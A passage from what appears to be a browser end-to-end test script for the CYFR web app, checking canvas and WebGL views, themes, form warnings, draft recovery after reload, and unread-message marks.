  assert.ok((await page.call(APP, shows, "textures", [[0.2, 0.5], [0.5, 0.5]])).every(orange));
  assert.equal(await page.call(APP, () => stored), 0, "no texture is made on the graphics card again");
  step("a scene that is changed is drawn anew with the textures that are on the graphics card already");

  const portReads = () => performance.getEntriesByType("resource").filter(({ name }) => new URL(name).pathname === "/api/v2/call/canvas.asset").length;
  assert.ok((await page.call(KERNEL, portReads)) >= assets.length, "the kernel broker fetched the picture and model");
  assert.equal(await page.call(APP, portReads), 0, "the application itself made no asset request over HTTP");
  assert.equal(await page.call(KERNEL, () => document.querySelectorAll("iframe").length), 1);
  step("the model is drawn in the sandboxed application from the kernel's fetched GLB bytes");

  await home.reload();
  await page.waitFor(APP, "the canvas is read-only during home loss", () => document.querySelector(".cv-readonly .cv-standing")?.textContent === "Out of reach. You see what was here last.");
  await page.waitFor(APP, "the canvas is live after reconnecting", () => document.querySelector(".cv:not(.cv-readonly) .cv-standing")?.textContent === "");
  assert.deepEqual(home.heard.map((text) => JSON.parse(text)).filter(({ op, stream, t }) => t === "frame" || /^(frame|layout)\./.test(op ?? stream ?? "")), []);
  step("the same canvas becomes read-only while the socket is down and becomes live again after reconnecting");

  await page.resize(360, 740);
  await press("On the canvas", ".tabs button");
  await page.waitFor(APP, "the thread's canvas in a hand", () => document.querySelector(".cv-markdown strong")?.checkVisibility());
  await press("Messages", ".tabs button");
  await page.waitFor(APP, "the thread's messages in a hand", () => document.querySelector(".talk textarea")?.checkVisibility());
  await page.resize(1280, 860);
  step("the thread's canvas and messages are both reachable in a hand");

  // ── the thread list and the panel's menu ───────────────
  const LONG = "release_notes_2026_12_28_final_reviewed_v2_candidate.md";
  const sized = async (width, height) => {
    await page.resize(width, height);
    await page.waitFor(APP, `a window ${width} wide`, (width) => innerWidth === width, width);
  };
  await sized(1280, 860);
  const today = await page.call(APP, () => Math.round(document.querySelector(".thread-link").getBoundingClientRect().height));
  assert.ok(today >= 32 && today <= 48, `the row of a list with one thread is ${today} pixels tall`);
  await page.call(APP, (title) => {
    const folded = document.querySelector(".new-thread");
    folded.open = true;
    folded.querySelector('input[aria-label="Title"]').value = title;
    [...folded.querySelectorAll("button")].find((made) => made.textContent === "New thread").click();
  }, LONG);
  await page.waitFor(APP, "the thread of a long name", isHeading, LONG);
  /** What of the open menu a pointer does not reach, by where each control stands. */
  const covered = () => [...document.querySelectorAll(".manage[open] .form-panel :is(input, button)")].filter((made) => {
    const { x, y, width, height } = made.getBoundingClientRect();
    return !made.contains(document.elementFromPoint(x + width / 2, y + height / 2));
  }).map((made) => made.getAttribute("aria-label") ?? made.textContent);
  await page.call(APP, () => document.querySelector('[aria-label="Keep beside the canvas"]').click());
  for (const width of [1440, 900, 720]) {
    await sized(width, 860);
    await page.call(APP, () => void (document.querySelector(".manage").open = true));
    assert.deepEqual([await page.call(APP, () => document.querySelectorAll(".manage[open] .form-panel :is(input, button)").length), await page.call(APP, covered), await page.call(APP, wide)], [3, [], []], `the menu over the canvas at ${width}`);
  }
  await page.call(APP, () => {
    document.querySelector(".manage").open = false;
    document.querySelector('[aria-label="Keep beside the canvas"]').click();
  });
  await sized(360, 740);
  await press("All threads", ".drawer");
  assert.deepEqual(await page.call(APP, wide), [], "a long name in the list in a hand");
  await sized(1280, 860);
  step("a list of one thread has a row of its own height, a long name keeps to the strip, and every control of the thread's menu is reached with the panel over the canvas");

  // ── a limit that a browser cannot read ─────────────────
  const caps = () => home.heard.map((text) => JSON.parse(text)).filter(({ op }) => op === "settings.update").map(({ args }) => args.caps);
  const LIMIT = "Storage for each person, in GB";
  /** Has the keyboard in the field of `label`, with all of what stands there chosen. */
  const chooses = (label) => {
    const field = [...document.querySelectorAll(".form label")].find((made) => made.querySelector("span")?.textContent === label).querySelector("input");
    field.closest("details").open = true;
    field.focus();
    field.select();
    return document.activeElement === field;
  };
  const sends = () => [...document.querySelectorAll(".form[open] .send")].at(-1).click();
  await press("Settings", ".rail button");
  await press("This CYFR", ".sections button");
  await page.waitFor(APP, "the limits", (label) => [...document.querySelectorAll(".form label span")].some((made) => made.textContent === label), LIMIT);
  await page.call(KERNEL, () => document.querySelector("iframe").focus());
  for (const typed of [".", "-", "1e"]) {
    assert.equal(await page.call(APP, chooses, LIMIT), true);
    await page.type(typed);
    await page.call(APP, sends);
    await page.waitFor(APP, `why "${typed}" isn’t sent`, (label) => document.querySelector(".form[open] .trouble").textContent === `${label} can’t be read. Write it in digits.`, LIMIT);
  }
  assert.deepEqual(caps(), []);
  assert.equal(await page.call(APP, chooses, LIMIT), true);
  await page.type("1.500000001");
  await page.call(APP, sends);
  await until("the limit that was typed", () => caps().length === 1);
  assert.deepEqual(caps(), [{ athanor_bytes: 1_500_000_001, seats_per_thread: 20 }]);
  // This home answers nothing to it, so the form stands filled in: its person lets go of it before they go elsewhere.
  await page.call(APP, () => [...document.querySelectorAll(".form[open] .form-actions button")].find((made) => made.textContent === "Cancel").click());
  step("a limit that a browser cannot read as a number is not taken away, and one that is typed is sent to the byte");

  // ── how one person's Prism looks ───────────────────────
  const PATH = "data/prism-appearance.json";
  const written = () => home.heard.map((text) => JSON.parse(text)).filter(({ op, args }) => op === "file.write" && args.path === PATH).map(({ args }) => JSON.parse(args.content.text));
  const chosen = () => document.documentElement.dataset.theme;
  const picks = (name) => {
    const card = [...document.querySelectorAll(".look")].find((made) => made.querySelector(".look-name").textContent === name);
    card?.click();
    return card?.getAttribute("aria-pressed");
  };
  const appearance = async () => {
    await press("Settings", ".rail button");
    await press("Appearance", ".sections button");
    await page.waitFor(APP, "the appearance", isHeading, "Appearance");
  };
  const today_ = async () => {
    await page.call(APP, () => document.querySelector(".thread-link").click());
    await page.waitFor(APP, "today's canvas", () => document.querySelector(".cv") !== null);
  };
  // Each theme's own ruling of the board, which nothing else there is painted in.
  for (const [name, id, ruling] of [["Grand Line", "grand-line", "#cdb581"], ["Hidden Leaf", "hidden-leaf", "#ddd1b2"], ["Citadel Dusk", "citadel", "#35322a"]]) {
    await appearance();
    assert.equal(await page.call(APP, picks, name), "true");
    assert.equal(await page.call(APP, chosen), id);
    await page.waitFor(APP, "that it was saved", () => document.querySelector(".look-kept").textContent === "Saved to this CYFR");
    // What else their file holds stays: that they were shown around.
    assert.deepEqual(written().at(-1), { version: 1, theme: id, lens: "studio", around: "done" });
    assert.deepEqual([await page.call(APP, wide), await page.call(APP, unnamed)], [[], []], name);
    await today_();
    await page.waitFor(APP, `the board in ${name}`, paints, ruling);
    assert.deepEqual([await page.call(APP, wide), await page.call(APP, unnamed)], [[], []], `a thread in ${name}`);
  }
  await page.goto(`${home.origin}/`);
  await page.waitFor(APP, "the theme that was kept, after a reload", () => document.documentElement.dataset.theme === "citadel");
  await page.waitFor(APP, "the board in it", paints, "#35322a");
  step("each theme is chosen from a picture of it, takes the whole page and the painted board, is saved in the person's own files, and is there after a reload");

  // ── the thread as a world ──────────────────────────────
  // This browser draws without a graphics chip, and a world far slower than the page puts up with. How long a frame took is said to it here: thirty a second, but for the step that shows what comes of a slow one.
  await page.call(APP, () => {
    const asks = globalThis.requestAnimationFrame.bind(globalThis);
    let [last, said] = [0, 0];
    globalThis.took = (ms) => Math.min(ms, 33);
    globalThis.requestAnimationFrame = (run) => asks((ms) => {
      // All that is drawn in one frame is told the same.
      if (ms !== last) [last, said] = [ms, said + globalThis.took(ms - last)];
      run(said);
    });
  });
  const lens = (name) => {
    [...document.querySelectorAll(".cv-lens button")].find((made) => made.textContent === name).click();
    return document.querySelector(".cv-world canvas") !== null;
  };
  const surface = () => {
    const { x, y, width, height } = document.querySelector(".cv-world-canvas").getBoundingClientRect();
    return { x: Math.round(x), y: Math.round(y), width: Math.round(width), height: Math.round(height) };
  };
  const seen = async (name) => {
    assert.equal(await page.call(APP, lens, name), true);
    // Each drawing surface is kept, to ask of it later whether it was let go of.
    await page.call(APP, () => void (globalThis.surfaces ??= []).push(document.querySelector(".cv-world-canvas")));
    await page.waitFor(APP, `the ${name} world drawn`, () => document.querySelector(".cv-world-note").textContent === "" && document.querySelector(".cv-world-failed").hidden && document.querySelector(".cv-world-canvas").width > 300);
    const from = await page.call(KERNEL, () => document.querySelector("iframe").getBoundingClientRect().y);
    const at = await page.call(APP, surface);
    // The world's own light, and not the page's: what floats over it is a small part of it.
    return until(`${name} on the screen`, async () => {
      const looks = await page.call(KERNEL, looksOf, (await page.screenshot()).toString("base64"), { ...at, y: Math.round(at.y + from) });
      return looks.colours > 5_000 && looks;
    });
  };
  // From one to the next and back before any is loaded: nothing is made for what nobody waits for. Studio's own context goes with it, and comes back with its scenes.
  // Its surface is there before anything draws on it, and has the board's size only once something does.
  await page.waitFor(APP, "Studio's 3D", () => document.querySelector("canvas.cv-gl")?.width > 300);
  await page.call(APP, () => {
    globalThis.contexts = [];
    globalThis.studio = document.querySelector("canvas.cv-gl");
    const { getContext } = HTMLCanvasElement.prototype;
    HTMLCanvasElement.prototype.getContext = function (kind, ...more) {
      const had = contexts.some(({ canvas }) => canvas === this);
      const made = getContext.call(this, kind, ...more);
      if (kind === "webgl2" && !had && this !== studio) contexts.push({ canvas: this, className: this.className });
      return made;
    };
    const press = (name) => [...document.querySelectorAll(".cv-lens button")].find((made) => made.textContent === name).click();
    for (const name of ["Voxel", "Citadel", "Studio"]) press(name);
  });
  await page.waitFor(APP, "Studio's new 3D context and the loss of its old one", () =>
    contexts.some(({ className }) => className === "cv-gl") && studio.getContext("webgl2").isContextLost());
  assert.deepEqual(await page.call(APP, () => contexts.map(({ className }) => className)), ["cv-gl"], "no context for a world nobody waited for");
  // Where there is no WebGL, a press of the pointer on a view leads on to the way back from it.
  await page.call(APP, () => {
    const { getContext } = HTMLCanvasElement.prototype;
    HTMLCanvasElement.prototype.getContext = function (kind, ...more) {
      return kind === "webgl2" && this.className === "cv-world-canvas" ? null : getContext.call(this, kind, ...more);
    };
    globalThis.webgl = () => void (HTMLCanvasElement.prototype.getContext = getContext);
  });
  const top = await page.call(KERNEL, () => document.querySelector("iframe").getBoundingClientRect().y);
  const middle = await page.call(APP, () => {
    const { x, y, width, height } = [...document.querySelectorAll(".cv-lens button")].find((made) => made.textContent === "Voxel").getBoundingClientRect();
    return { x: x + width / 2, y: y + height / 2 };
  });
  for (const type of ["mousePressed", "mouseReleased"]) await page.devtools("Input.dispatchMouseEvent", { type, x: middle.x, y: middle.y + top, button: "left", clickCount: 1 });
  await page.waitFor(APP, "what is said of a world that isn’t there", () => !document.querySelector(".cv-world-failed").hidden);
  assert.deepEqual(await page.call(APP, () => [document.activeElement.textContent, document.querySelector(".cv-world-ground").inert]), ["Back to Studio", true]);
  await page.call(APP, () => {
    webgl();
    document.activeElement.click();
  });
  await page.waitFor(APP, "Studio, from there", () => document.querySelector("canvas.cv-gl") !== null);
  const [sunlit, torchlit] = [await seen("Voxel"), await seen("Citadel")];
  assert.deepEqual(await page.call(APP, () => [document.querySelectorAll("canvas.cv-gl").length, contexts.filter(({ canvas }) => !canvas.getContext("webgl2").isContextLost()).map(({ className }) => className)]), [0, ["cv-world-canvas"]], "one context at a time");
  assert.ok(sunlit.light > 1.5 * torchlit.light, `sunlit ${JSON.stringify(sunlit)}, torchlit ${JSON.stringify(torchlit)}`);
  assert.deepEqual(written().at(-1), { version: 1, theme: "citadel", lens: "citadel", around: "done" });
  assert.deepEqual([await page.call(APP, wide), await page.call(APP, unnamed)], [[], []], "a world");
  step("the thread is walked as a sunlit village and as a torchlit hall, each drawn by WebGL in light of its own, and the view is saved");

  const acts = () => home.heard.map((text) => JSON.parse(text)).filter(({ op }) => op === "canvas.act").map(({ args }) => [args.node, args.did]);
  // By keyboard: on from landmark to landmark until the one that is wanted is named.
  await page.call(APP, () => {
    const ground = document.querySelector(".cv-world-ground");
    ground.focus();
    for (let nth = 0; nth < 20 && !document.querySelector(".cv-world > .unseen").textContent.startsWith("Book the rooms"); nth++) ground.dispatchEvent(new KeyboardEvent("keydown", { key: "ArrowRight", cancelable: true }));
    ground.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", cancelable: true }));
  });
  await page.waitFor(APP, "the panel of the button", () => document.querySelector(".cv-world-panel:not([hidden]) .cv-press")?.textContent === "Book the rooms");
  await page.call(APP, () => document.querySelector(".cv-world-panel .cv-press").click());
  await until("the press reached the home", () => acts().length === 1);
  assert.deepEqual(acts(), [["book", { pressed: {} }]]);
  await press("Point in thread", ".cv-world-panel button");
  assert.match(await page.call(APP, () => document.querySelector(".composer .pointing").textContent), /^Pointing · 1 Canvas item/);
  const goes = () => [...document.querySelectorAll(".cv-world-panel .acts button")].find((made) => made.textContent === "Point in thread").getAttribute("aria-pressed") + document.querySelector(".cv-world-pointed").textContent;
  assert.equal(await page.call(APP, goes), "trueIt goes with your next message.");
  await press("Leave it out", ".composer .pointing button");
  assert.equal(await page.call(APP, goes), "false", "and the panel says so too");
  await press("Close", ".cv-world-panel button");
  // By pointer: the middle of the newest message's light is found by going to it, and a press there opens it.
  const pressAt = async () => {
    const from = await page.call(KERNEL, () => document.querySelector("iframe").getBoundingClientRect().y);
    const { x, y, width, height } = await page.call(APP, surface);
    for (const type of ["mousePressed", "mouseReleased"]) await page.devtools("Input.dispatchMouseEvent", { type, x: x + width / 2, y: y + from + height / 2, button: "left", clickCount: 1 });
  };
  await page.call(APP, () => document.querySelector(".cv-world-ground").dispatchEvent(new KeyboardEvent("keydown", { key: "ArrowLeft", cancelable: true })));
  // It is gone to in so many frames, which take this browser far longer: on a slow computer longer than any one call is waited for.
  await page.call(APP, () => {
    globalThis.framesLeft = 60;
    const next = () => void (--globalThis.framesLeft > 0 && requestAnimationFrame(next));
    next();
  });
  await until("the way to the newest message", () => page.call(APP, () => globalThis.framesLeft <= 0));
  await pressAt();
  await page.waitFor(APP, "the panel of what the pointer pressed", () => document.querySelector(".cv-world-panel:not([hidden]) h3") !== null);
  step("a control in the world's panel is the node's own and acts in the home, an item is pointed at in the chat, and a press of the pointer opens what it meets");

  const tooSlow = "This computer draws this too slowly, so you see a still picture.";
  /** What stands over the world, and whether anything still draws it. */
  const still = () => {
    const [failed, pictures] = [document.querySelector(".cv-world-failed"), [...document.querySelectorAll(".cv-world-ground canvas")]];
    return failed.checkVisibility() && { says: failed.querySelector("p").textContent, keys: [...failed.querySelectorAll("button")].filter((made) => made.checkVisibility()).map((made) => made.textContent), drawn: pictures.map((canvas) => canvas.getContext("webgl2") !== null) };
  };
  await page.call(APP, () => void (globalThis.took = () => 120));
  const before = await page.call(APP, surface);
  assert.deepEqual(await page.waitFor(APP, "the world as a still picture", still), { says: `${tooSlow} Everything here is in Studio too.`, keys: ["Try 3D again", "Back to Studio"], drawn: [false] });
  assert.deepEqual(await page.call(APP, surface), before, "the picture has the place of the world");
  const from = await page.call(KERNEL, () => document.querySelector("iframe").getBoundingClientRect().y);
  assert.ok((await page.call(KERNEL, looksOf, (await page.screenshot()).toString("base64"), { ...before, y: Math.round(before.y + from) })).colours > 5_000, "and is what was last drawn");
  await page.call(APP, () => void (globalThis.took = () => 33));
  await press("Try 3D again", ".cv-world-failed button");
  await page.waitFor(APP, "the world again", () => document.querySelector(".cv-world-note").textContent === "" && document.querySelector(".cv-world-failed").hidden && document.querySelector(".cv-world-canvas").width > 300);
  step("a world this computer draws too slowly stands still as its last picture, says why, and is tried again");

  await page.resize(360, 740);
  await press("On the canvas", ".tabs button");
  await page.waitFor(APP, "the ways to walk it, in a hand", () => [...document.querySelectorAll(".cv-lens button")].every((made) => made.checkVisibility() && made.getBoundingClientRect().right <= innerWidth && made.getBoundingClientRect().height >= 40));
  assert.deepEqual(await page.call(APP, wide), []);
  await page.resize(1280, 860);
  assert.equal(await page.call(APP, lens, "Studio"), false, "the world's drawing surface is off the page");
  await page.waitFor(APP, "the board again", paints, "#35322a");
  assert.deepEqual(await page.call(APP, () => surfaces.map((canvas) => canvas.getContext("webgl2").isContextLost())), [true, true], "each world let go of its context");
  await appearance();
  await page.call(APP, picks, "CYFR Classic");
  await until("the look it began with", () => written().at(-1).theme === "system" && written().at(-1).lens === "studio");
  assert.equal(await page.call(APP, chosen), undefined);
  await today_();
  step("the ways to walk a thread are reached in a hand, and Studio is as it was, with no WebGL context left behind");

  // A form of the application's whose call the home refuses only once it was signed for: its page says so before anything else, and opens the form again, as it was sent, once its person asks.
  /** Fills in the form to connect a server, and sends it. */
  const connects = (called, address) => {
    const form = [...document.querySelectorAll("details")].find((made) => made.querySelector("summary")?.textContent === "Connect this server");
    form.open = true;
    for (const [label, value] of [["Name", called], ["Address", address]]) {
      const field = [...form.querySelectorAll("label")].find((made) => made.querySelector("span")?.textContent === label).querySelector("input");
      field.value = value;
      for (const type of ["input", "change"]) field.dispatchEvent(new Event(type, { bubbles: true }));
    }
    const tools = form.querySelector('select[aria-label="Tools"]');
    tools.value = "all";
    tools.dispatchEvent(new Event("change", { bubbles: true }));
    [...form.querySelectorAll("button")].find((made) => made.textContent === "Connect this server").click();
  };
  /** How the form to connect a server stands: whether it is open, and what is filled in. Whether that is as `wanted`, where something is. */
  const connecting = (wanted) => {
    const form = [...document.querySelectorAll("details")].find((made) => made.querySelector("summary")?.textContent === "Connect this server");
    const typed = (label) => [...(form?.querySelectorAll("label") ?? [])].find((made) => made.querySelector("span")?.textContent === label)?.querySelector("input")?.value;
    const stands = [Boolean(form?.open), typed("Name"), typed("Address")].join(" ");
    return wanted === undefined ? stands : stands === wanted;
  };
  /** What the page says at its top of a change that was not made, once all six servers of its list are there and it is all on the screen with nothing scrolled. */
  const said = () => {
    const says = document.querySelector(".sheet > .handed:not([hidden])");
    if (!says || document.querySelectorAll(".rows .row").length < 6) return "";
    const { top, bottom } = says.getBoundingClientRect();
    return top >= 0 && bottom <= innerHeight && document.querySelector(".page").scrollTop === 0 ? says.querySelector("p").textContent : "";
  };
  // At a desk, and in a hand, with a list of six on the page.
  for (const [width, height] of [[1280, 860], [360, 640]]) {
    await page.resize(width, height);
    await press("Settings", ".rail button");
    await press("Tool servers", ".sections button");
    await page.waitFor(APP, "the form for a server", () => [...document.querySelectorAll("details summary")].some((made) => made.textContent === "Connect this server"));
    await page.call(APP, connects, "taken", "https://mcp.example/mcp");
    await answer("Connect this server", "Sign");
    await sign();
    await page.waitFor(KERNEL, "the home's refusal", () => document.querySelector("dialog.form[open]")?.textContent.includes("You have a server called that already."));
    await page.call(KERNEL, shut);
    await page.waitFor(APP, `what the page says of it, in sight at ${width} wide over a list of six`, said);
    assert.equal(await page.call(APP, said), "Your change to taken wasn’t made: You have a server called that already.");
    // Nothing was opened or filled in for it.
    assert.equal(await page.call(APP, connecting), "false  ");
    await press("Open it again", ".sheet > .handed button");
    await page.waitFor(APP, "the form as it was sent", connecting, "true taken https://mcp.example/mcp");
    await page.waitFor(APP, "that the page says it no more", () => !document.querySelector(".sheet > .handed:not([hidden])"));
    // What was sent stands in the form as what its person filled in: leaving the page says so at the first press, and they let go of it.
    await page.call(APP, () => document.querySelector(".thread-link").click());
    await page.waitFor(APP, "what is said of the form that is filled in", () => [...document.querySelectorAll(".notes .trouble")].some((made) => made.textContent === "Connect this server is filled in and not sent. Press again to discard it."));
    await page.call(APP, () => [...document.querySelectorAll("details")].find((made) => made.querySelector("summary")?.textContent === "Connect this server").querySelectorAll(".form-actions button")[0].click());
  }
  await page.resize(1280, 860);
  await today_();
  step("a call the home refuses once it was signed for is said at the top of its page, in sight at a desk and in a hand over a list of six, and its form opens again as it was sent once its person asks");

  // ── what is filled in, as something leads elsewhere ────────
  const heardBefore = home.heard.length;
  const heardOf = (op) => home.heard.slice(heardBefore).map((text) => JSON.parse(text)).filter((frame) => frame.op === op).length;
  /** Opens the form of the page that has a field for `like`, puts the keyboard in that field, and answers what the form is called. */
  const fillsIn = (like) => {
    const field = [...document.querySelectorAll(".page .form input, .page .form textarea")].find((made) => made.placeholder === like);
    const form = field.closest(".form");
    if (!form.open) form.querySelector("summary").click();
    field.focus();
    return form.querySelector("summary").textContent;
  };
  const inForm = (like, key) => [...[...document.querySelectorAll(".page .form input, .page .form textarea")].find((made) => made.placeholder === like).closest(".form").querySelectorAll(".form-actions button")].find((made) => made.textContent === key || made.classList.contains(key)).click();
  /** What the lines over the page say: what is asked of whoever leaves, and where something leads while the page stays. */
  const noted = () => [[...document.querySelectorAll(".notes .trouble")].map((made) => made.textContent).join(""), document.querySelector(".notes .led").textContent];
  const types = async (like, text) => {
    await page.call(KERNEL, () => document.querySelector("iframe").focus());
    const title = await page.call(APP, fillsIn, like);
    await page.type(text);
    return title;
  };
  await press("Entries", ".rail button");
  await page.waitFor(APP, "the entries", () => document.querySelector(".row button") !== null);
  await page.call(APP, () => [...[...document.querySelectorAll(".row")].find((row) => row.querySelector(".mono")?.textContent === "r:local.http").querySelectorAll("button")].find((made) => made.textContent === "Details").click());
  await page.waitFor(APP, "the reagent's page", isHeading, "r:local.http");
  await page.waitFor(APP, "what copies it", () => [...document.querySelectorAll(".page .form input")].some((made) => made.placeholder === "yourname.thing"));
  const COPY = await types("yourname.thing", "me.http");
  await types("api#fetch", "api#fetch");
  // Something that was done leads on: the run is started once, the page stays with what is typed, and the way to the run is offered.
  await page.call(APP, inForm, "api#fetch", "send");
  await page.waitFor(APP, "that the run was started, with the way to it", (says) => document.querySelector(".notes .led").textContent === says, `The run was started. ${COPY} is filled in and not sent. Open the run`);
  assert.deepEqual([await page.call(APP, isHeading, "r:local.http"), heardOf("run.start"), (await page.call(APP, noted))[0]], [true, 1, ""]);
  // So does a thread that is begun from the strip, and the list that comes with it takes nobody anywhere.
  const threadsBefore = await page.call(APP, () => document.querySelectorAll(".thread-link").length);
  await page.call(APP, () => {
    const fold = document.querySelector("details.new-thread");
    if (!fold.open) fold.querySelector("summary").click();
    [...fold.querySelectorAll("label")].find((made) => made.querySelector("span")?.textContent === "Title").querySelector("input").focus();
  });
  await page.type("Begun beside a form");
  await page.call(APP, () => [...document.querySelectorAll("details.new-thread button")].find((made) => made.textContent === "New thread").click());
  await page.waitFor(APP, "that the thread was made, with the way to it", (says) => document.querySelector(".notes .led").textContent === says, `The thread was made. ${COPY} is filled in and not sent. Open the thread`);
  await page.waitFor(APP, "the thread in the list", (before) => document.querySelectorAll(".thread-link").length === before + 1, threadsBefore);
  await sleep(GUARD_MS + 200);
  assert.deepEqual([await page.call(APP, isHeading, "r:local.http"), heardOf("thread.create"), heardOf("run.start"), (await page.call(APP, noted))[0]], [true, 1, 1, ""]);
  // Whoever presses the way is asked, and a double click is one press: the second counts once the question could be read.
  const ASKS = `${COPY} is filled in and not sent. Press again to discard it.`;
  await page.call(APP, () => {
    const way = document.querySelector(".notes .led button");
    way.click();
    way.click();
  });
  assert.deepEqual([await page.call(APP, isHeading, "r:local.http"), (await page.call(APP, noted))[0]], [true, ASKS]);
  // Typing on ends the question, and so does Cancel: the next press is a first one.
  await types("yourname.thing", "2");
  assert.equal((await page.call(APP, noted))[0], "");
  await sleep(GUARD_MS + 50);
  await press("Files", ".rail button");
  assert.deepEqual([await page.call(APP, isHeading, "r:local.http"), (await page.call(APP, noted))[0]], [true, ASKS]);
  await page.call(APP, inForm, "yourname.thing", "Cancel");
  assert.equal((await page.call(APP, noted))[0], "");
  await types("yourname.thing", "3");
  await press("Open the thread", ".notes .led button");
  assert.deepEqual([await page.call(APP, isHeading, "r:local.http"), (await page.call(APP, noted))[0]], [true, ASKS]);
  await sleep(GUARD_MS + 50);
  await press("Open the thread", ".notes .led button");
  await page.waitFor(APP, "the thread that was made", isHeading, "Begun beside a form");
  assert.deepEqual(await page.call(APP, noted), ["", ""]);
  step("what was done leads on once while a form stands filled in: the page stays and offers the way, whoever presses it is asked, a double click is one press, and typing on or Cancel ends the question");

  // On Registries each change is made to all that was read: a row's key says which form stands filled in, and changes nothing.
  await press("Settings", ".rail button");
  await press("Registries", ".sections button");
  await page.waitFor(APP, "the registries", () => [...document.querySelectorAll(".page .form input")].some((made) => made.placeholder === "https://registry.example"));
  const USES = await types("https://registry.example", "https://more.example");
  await page.call(APP, () => [...document.querySelectorAll(".page .row button")].find((made) => made.textContent === "Remove").click());
  await page.waitFor(APP, "what the row's key says of the form", (says) => [...document.querySelectorAll(".page .trouble")].some((made) => made.textContent === says && made.checkVisibility()), `${USES} is filled in and not sent. Send it or press Cancel first.`);
  assert.deepEqual([heardOf("registry.defaults"), await page.call(APP, () => [...document.querySelectorAll(".page .form input")].find((made) => made.placeholder === "https://registry.example").value)], [0, "https://more.example"]);
  await page.call(APP, inForm, "https://registry.example", "Cancel");
  step("a row's key on Registries says which form is filled in and not sent, and changes nothing");

  // A tile's answer that was begun, and whose question was answered on another screen while its person was on another page, is said with its words as they come back.
  await today_();
  const asked = await page.call(APP, () => document.querySelectorAll(".said li.tile").length);
  home.say({ tile: { tile_kind: "question", title: "And when?", asks: "one", choices: ["Now", "Later"] } });
  await page.waitFor(APP, "what the new tile asks", (before) => document.querySelectorAll(".said li.tile").length === before + 1 && [...document.querySelectorAll(".said li.tile")].at(-1).querySelector("textarea") !== null, asked);
  await page.call(KERNEL, () => document.querySelector("iframe").focus());
  await page.call(APP, () => [...document.querySelectorAll(".said li.tile")].at(-1).querySelector("textarea").focus());
  await page.type("On Friday");
  await press("Files", ".rail button");
  await page.waitFor(APP, "the files", isHeading, "Files");
  home.answersTile("And when?", "Now");
  await press("Threads", ".rail button");
  await page.waitFor(APP, "what is said of the answer that was not sent", () => [...document.querySelectorAll(".said li.tile")].at(-1)?.querySelector(".trouble")?.textContent === "This question is no longer open. Your answer wasn’t sent: On Friday");
  step("an answer that was begun for a tile is said with its words on coming back, once its question was answered elsewhere");

  // ── what was written and not sent, at a reload ─────────────
  const composed = () => document.querySelector(".composer textarea")?.value;
  const reloads = async () => {
    const was = await page.call(KERNEL, () => performance.timeOrigin);
    await page.call(KERNEL, () => void setTimeout(() => location.reload()));
    await page.waitFor(KERNEL, "the page anew", (was) => performance.timeOrigin !== was, was);
    await page.waitFor(APP, "the composer", () => document.querySelector(".composer textarea") !== null);
  };
  await page.call(APP, () => document.querySelector(".composer textarea").focus());
  await page.type("half a thought");
  await page.waitFor(KERNEL, "the words in the tab", () => sessionStorage.getItem("cyfr.draft")?.includes("half a thought"));
  await reloads();
  await page.waitFor(APP, "the words that weren’t sent", () => document.querySelector(".composer textarea").value === "half a thought");
  await page.call(APP, () => {
    const box = document.querySelector(".composer textarea");
    box.value = "";
    box.dispatchEvent(new Event("input"));
  });
  await page.waitFor(KERNEL, "nothing in the tab once nothing is unsent", () => sessionStorage.getItem("cyfr.draft") === null);
  await reloads();
  assert.equal(await page.call(APP, composed), "");
  step("what was written and not sent is there again after a reload, and the tab keeps nothing once nothing is unsent");

  // ── what others do, on a page that nobody pressed ──────────
  const SHARED = "sth_01a09fee-045b-770b-b745-a62792bb8701";
  const saw = (thread) => home.heard.map((frame) => JSON.parse(frame)).filter(({ op, args }) => op === "thread.seen" && args.thread.startsWith(thread)).length;
  // Without its pictures: whoever leaves a thread calls off those still being read, and a browser does not always say that such a one is over.
  await page.goto("about:blank");
  home.canvas = undefined;
  await page.goto(`${home.origin}/`);
  await page.waitFor(APP, "today's thread again", isHeading, "Today");
  // What comes while its person only looks at it is before their eyes: the page has the focus once it is loaded.
  const sawBefore = saw("thr_");
  home.say({ message: { id: "msg_01a09fee-045b-770b-b745-a62792bb8790", at: Date.now(), author: { aqua: ME }, body: "Good morning." } });
  await until("that it was seen", () => saw("thr_") > sawBefore);
  home.shares({ thread: SHARED, title: "Garden" });
  home.say({ message: { id: "msg_01a09fee-045b-770b-b745-a62792bb8791", at: Date.now(), author: { person: OTHER_PERSON }, body: "Shall we?" } }, SHARED);
  await page.waitFor(APP, "the mark at the new thread", () => [...document.querySelectorAll(".thread-link")].find((link) => link.textContent.startsWith("Garden"))?.querySelector(".news"));
  await page.waitFor(KERNEL, "the sign in the tab's title", () => document.title === "• CYFR");
  home.shares({ thread: SHARED, title: "Orchard" });
  await page.waitFor(APP, "its new title", () => [...document.querySelectorAll(".thread-title")].some((title) => title.textContent === "Orchard"));
  await page.call(APP, () => [...document.querySelectorAll(".thread-link")].find((link) => link.textContent.startsWith("Orchard")).click());
  await until("that it was seen as well", () => saw(SHARED) === 1);
  await page.waitFor(KERNEL, "the tab's title as it was", () => document.title === "CYFR");
  // What comes while a panel lies over the messages is not seen: whoever goes elsewhere from there finds it marked, and whoever closes it has seen it.
  for (const width of [720, 320]) {
    await page.resize(width, 740);
    // By the pointer, as a person does: a script's press leaves the focus where it was, and the panel open.
    const pressed = async (selector, starts) => {
      // What is where it stands once the page was drawn at its size. The kernel's page then draws with it: until it has, a browser gives a press over the frame to the kernel's page, as one on the frame itself, and the application hears nothing.
      for (const where of [APP, KERNEL]) await page.call(where, () => new Promise((drawn) => requestAnimationFrame(() => requestAnimationFrame(drawn))));
      const from = await page.call(KERNEL, () => document.querySelector("iframe").getBoundingClientRect().y);
      const { x, y } = await page.call(APP, (selector, starts) => {
        const { x, y, width, height } = [...document.querySelectorAll(selector)].find((made) => made.textContent.trim().startsWith(starts) && made.checkVisibility()).getBoundingClientRect();
        return { x: x + width / 2, y: y + height / 2 };
      }, selector, starts);
      await page.press(x, from + y);
    };
    for (const leaves of [true, false]) {
      const had = saw(SHARED);
      await pressed(".manage > summary", "");
      await page.waitFor(APP, "the panel", () => document.querySelector(".manage[open] .form-panel input"));
      home.say({ message: { id: `msg_01a09fee-045b-770b-b745-a62792b${width}${leaves ? 1 : 2}0`, at: Date.now(), author: { person: OTHER_PERSON }, body: "Water now?" } }, SHARED);
      await page.waitFor(KERNEL, "the sign in the tab's title", () => document.title === "• CYFR");
      await sleep(300);
      assert.equal(saw(SHARED), had, `nothing is told as seen under the panel, at ${width}`);
      if (leaves) {
        await pressed(".rail button", "Entries");
